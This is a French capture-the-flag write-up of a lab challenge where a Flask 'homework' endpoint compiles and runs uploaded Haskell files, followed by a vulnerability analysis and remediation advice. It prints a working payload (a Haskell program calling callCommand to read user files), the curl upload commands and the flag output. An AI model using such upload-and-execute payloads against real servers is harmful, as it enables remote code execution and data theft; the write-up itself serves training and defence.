# S'amuser avec des objets fonctionnels

| Champ | Valeur |
|---|---|
| Auteur principal | Ladji |
| Relu/reproduit par | <à compléter par ton coéquipier> |
| Difficulté / groupe | Facile / Injection |
| Cible | 10.10.0.2 |
| Date | 31/08/2026 |

## Résumé
Une appli web Flask (port 5001) proposait d'envoyer un fichier `.hs` (Haskell) censé être "corrigé" par un outil automatique. En réalité, le fichier envoyé est compilé puis **exécuté directement par le serveur**. En glissant un appel système (`callCommand`) dans le programme Haskell, on exécute une commande arbitraire côté serveur et on récupère le flag.

## 1. Reconnaissance
```bash
$ nmap -Pn -sV -sC -p- 10.10.0.2 -oN recon/objets_fonctionnels/nmap.txt
```
Ports trouvés : 22/tcp (SSH), 5001/tcp (Werkzeug/Flask Python 3.13.5).

## 2. Énumération
```bash
$ curl http://10.10.0.2:5001/homework
```
La page "Homework" demande d'uploader un fichier `.hs` qui sera envoyé à un "outil de correction automatique".

## 3. Exploitation
Fichier envoyé :
```haskell
import System.Process (callCommand)

main :: IO ()
main = do
  putStrLn "I love Haskell"
  callCommand "cat /home/*/user.txt"
```
```bash
$ curl -F "file=@pwn.hs" http://10.10.0.2:5001/homework
$ curl http://10.10.0.2:5001/uploads/pwn.hs
[1 of 2] Compiling Main
[2 of 2] Linking /var/www/html/uploads/pwn
EPI{h4sK377_C4n_83_r3vsh3ll_4s_W3lL}
I love Haskell
```
Le serveur compile puis exécute réellement le fichier uploadé : notre commande cachée (`callCommand`) s'exécute avec les droits du serveur, révélant le flag.

**Flag user** : `EPI{h4sK377_C4n_83_r3vsh3ll_4s_W3lL}`

## 4. Élévation de privilèges
Non applicable : un seul flag "user" demandé.

## 5. Analyse de vulnérabilité

### Vulnérabilité : Exécution de code arbitraire via upload de fichier (Unrestricted File Upload → RCE)
- **Composant affecté** : endpoint `/homework` de l'appli Flask, qui compile et exécute tout fichier `.hs` uploadé
- **Type / référence** : CWE-434 (Unrestricted Upload of File with Dangerous Type), OWASP A03:2021 - Injection
- **Impact** : exécution de commandes arbitraires côté serveur (Remote Code Execution)
- **Pourquoi c'est dangereux** : n'importe qui peut uploader un programme qui exécute n'importe quelle commande système avec les droits du serveur — vol de données, prise de contrôle totale, pivot vers d'autres machines
- **Preuve d'exploitation** : voir section 3
- **Remédiation proposée** : ne jamais exécuter du code fourni par un utilisateur non authentifié ; si l'exécution est nécessaire, l'isoler dans un bac à sable strictement cloisonné (sans accès réseau/fichiers sensibles) et désactiver les appels système (`callCommand`/`System.Process`)

## 6. Preuves
- `recon/objets_fonctionnels/nmap.txt`
- `recon/objets_fonctionnels/pwn.hs`

## 7. Ce qu'on en retient
"Exécuter le code de l'utilisateur pour le corriger" est en soi une porte grande ouverte : dès qu'un serveur exécute du code fourni de l'extérieur, il faut le traiter comme totalement hostile.
